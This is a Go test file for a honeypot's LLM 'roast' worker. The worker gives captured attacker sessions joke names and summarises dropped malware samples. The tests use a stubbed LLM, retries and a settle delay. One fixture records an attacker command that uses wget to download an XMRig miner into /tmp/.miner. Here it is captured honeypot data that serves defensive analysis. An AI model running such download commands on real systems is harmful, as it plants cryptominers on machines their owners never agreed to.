package roast

import (
	"context"
	"io"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
	"github.com/tstromberg/confuSSHion/pkg/llm"
	"github.com/tstromberg/confuSSHion/pkg/master/store"
)

type fakeLLMTransport struct {
	body string
}

func (f fakeLLMTransport) RoundTrip(_ *http.Request) (*http.Response, error) {
	return &http.Response{
		StatusCode: http.StatusOK,
		Header:     http.Header{"Content-Type": []string{"application/json"}},
		Body:       io.NopCloser(strings.NewReader(f.body)),
	}, nil
}

func TestWorkerRoastsPendingPersonality(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC()
	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "roast-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		Password:  "123456",
		RemoteIP:  "203.0.113.5",
		StartTime: now,
		EndTime:   now.Add(3 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "apt-get update", Output: "-bash: apt-get: command not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	hash := sess.PersonalityHash

	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The apt-get Amnesiac\",\"latin_name\":\"Botulus aptgetus\",\"archetype\":\"Confused Linux Bot\",\"roast\":\"Demanded apt-get from a 2014 SPARC Solaris server.\",\"dignity_score\":\"1/10 — defeated by SunOS 5.11\",\"signature_move\":\"Ignoring stderr\"}"}}]}`
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: fakeLLMTransport{body: replyJSON}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected 1 roasted personality, got %d", got)
	}

	p, err := st.GetPersonality(ctx, hash)
	if err != nil {
		t.Fatalf("get personality: %v", err)
	}
	if p.Name != "The apt-get Amnesiac" || p.LatinName != "Botulus aptgetus" || p.LLMStatus != "done" {
		t.Fatalf("unexpected roasted personality: %+v", p)
	}
}

type flakyLLMTransport struct {
	calls int
	failN int
	body  string
}

func (f *flakyLLMTransport) RoundTrip(_ *http.Request) (*http.Response, error) {
	f.calls++
	if f.calls <= f.failN {
		return &http.Response{
			StatusCode: http.StatusServiceUnavailable,
			Status:     "503 Service Unavailable",
			Header:     http.Header{"Content-Type": []string{"text/plain"}},
			Body:       io.NopCloser(strings.NewReader("overloaded")),
		}, nil
	}
	return &http.Response{
		StatusCode: http.StatusOK,
		Header:     http.Header{"Content-Type": []string{"application/json"}},
		Body:       io.NopCloser(strings.NewReader(f.body)),
	}, nil
}

func TestWorkerRetriesWithBackoffAndRecovers(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC()
	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "retry-1",
		Env:       "haiku",
		Hostname:  "shredder",
		OS:        "Haiku R1/beta5",
		Arch:      "x86_64",
		User:      "user",
		RemoteIP:  "198.51.100.5",
		StartTime: now,
		EndTime:   now.Add(2 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "systemctl restart sshd", Output: "bash: systemctl: command not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}

	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The Systemd Ghost\",\"latin_name\":\"Daemonus confusedus\",\"archetype\":\"Lost Linux Bot\",\"roast\":\"Demanded systemd on Haiku OS.\",\"dignity_score\":\"1/10 — Haiku said no\",\"signature_move\":\"Calling systemctl everywhere\"}"}}]}`
	tr := &flakyLLMTransport{failN: 1, body: replyJSON}
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: tr},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	worker.baseBackoff = 10 * time.Millisecond
	worker.maxAttempts = 3

	// Attempt 1 fails -> stays pending with llm_attempts=1 and future next_retry.
	if got := worker.ProcessPending(ctx, 5); got != 0 {
		t.Fatalf("expected 0 succeeded on flaky attempt 1, got %d", got)
	}
	p, err := st.GetPersonality(ctx, sess.PersonalityHash)
	if err != nil {
		t.Fatalf("get personality after fail: %v", err)
	}
	if p.LLMStatus != "pending" || p.LLMAttempts != 1 {
		t.Fatalf("expected pending with 1 attempt, got status=%s attempts=%d", p.LLMStatus, p.LLMAttempts)
	}

	// Because llm_next_retry is unix-second granular, push it into the past or wait briefly.
	if err := st.RecordRoastFailure(ctx, sess.PersonalityHash, time.Now().UTC().Add(-time.Second), 3); err != nil {
		t.Fatalf("backdate retry: %v", err)
	}
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected recovery on attempt 2, got %d", got)
	}
	p, err = st.GetPersonality(ctx, sess.PersonalityHash)
	if err != nil {
		t.Fatalf("get personality after recovery: %v", err)
	}
	if p.LLMStatus != "done" || p.LLMAttempts != 0 || p.Name != "The Systemd Ghost" {
		t.Fatalf("unexpected recovered personality: %+v", p)
	}
}

func TestWorkerDescribesPendingSample(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	const sha = "3333333333333333333333333333333333333333333333333333333333333333"
	now := time.Now().UTC()
	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "sample-desc-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		RemoteIP:  "203.0.113.8",
		StartTime: now,
		EndTime:   now.Add(4 * time.Second),
		Samples: []ingest.Sample{
			{
				TS:       now.Add(time.Second),
				SHA256:   sha,
				Size:     131072,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/tmp/.miner",
				Command:  "wget http://198.51.100.2/m -O /tmp/.miner",
				Verdict:  `{"status":"analyzed","severity":"hostile","reason":"XMRig miner","findings":[{"id":"mining/xmrig","desc":"XMRig miner strings","crit":5}]}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	// Mark personality already roasted so ProcessPending only runs the sample describer.
	if err := st.SaveRoast(ctx, &store.Personality{Hash: sess.PersonalityHash, Name: "Already Roasted"}); err != nil {
		t.Fatalf("mark personality done: %v", err)
	}

	replyJSON := `{"choices":[{"message":{"content":"{\"description\":\"An x86_64 ELF XMRig Monero cryptominer dropped to /tmp/.miner on a SPARC Solaris honeypot where it cannot even execute.\"}"}}]}`
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: fakeLLMTransport{body: replyJSON}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected 1 described sample, got %d", got)
	}

	sv, err := st.GetSample(ctx, sha)
	if err != nil {
		t.Fatalf("get sample: %v", err)
	}
	if sv.LLMStatus != "done" || !strings.Contains(sv.LLMDesc, "XMRig") {
		t.Fatalf("unexpected described sample: %+v", sv)
	}
}

func TestWorkerSettleDelayHoldsFreshBurst(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC()
	if _, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "burst-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		Password:  "123456",
		RemoteIP:  "203.0.113.5",
		StartTime: now,
		EndTime:   now.Add(time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "exec", Input: "uname -m", Output: "sun4v\n"},
		},
	}); err != nil {
		t.Fatalf("ingest: %v", err)
	}

	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The Quick Scout\",\"latin_name\":\"Botulus fastus\",\"archetype\":\"Scout\",\"roast\":\"Ran one command.\",\"dignity_score\":\"2/10\",\"signature_move\":\"uname\"}"}}]}`
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: fakeLLMTransport{body: replyJSON}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	worker.SetSettleDelay(2 * time.Minute)
	if got := worker.ProcessPending(ctx, 5); got != 0 {
		t.Fatalf("expected 0 roasts while settling, got %d", got)
	}
	worker.SetSettleDelay(0)
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected 1 roast once settle delay cleared, got %d", got)
	}
}
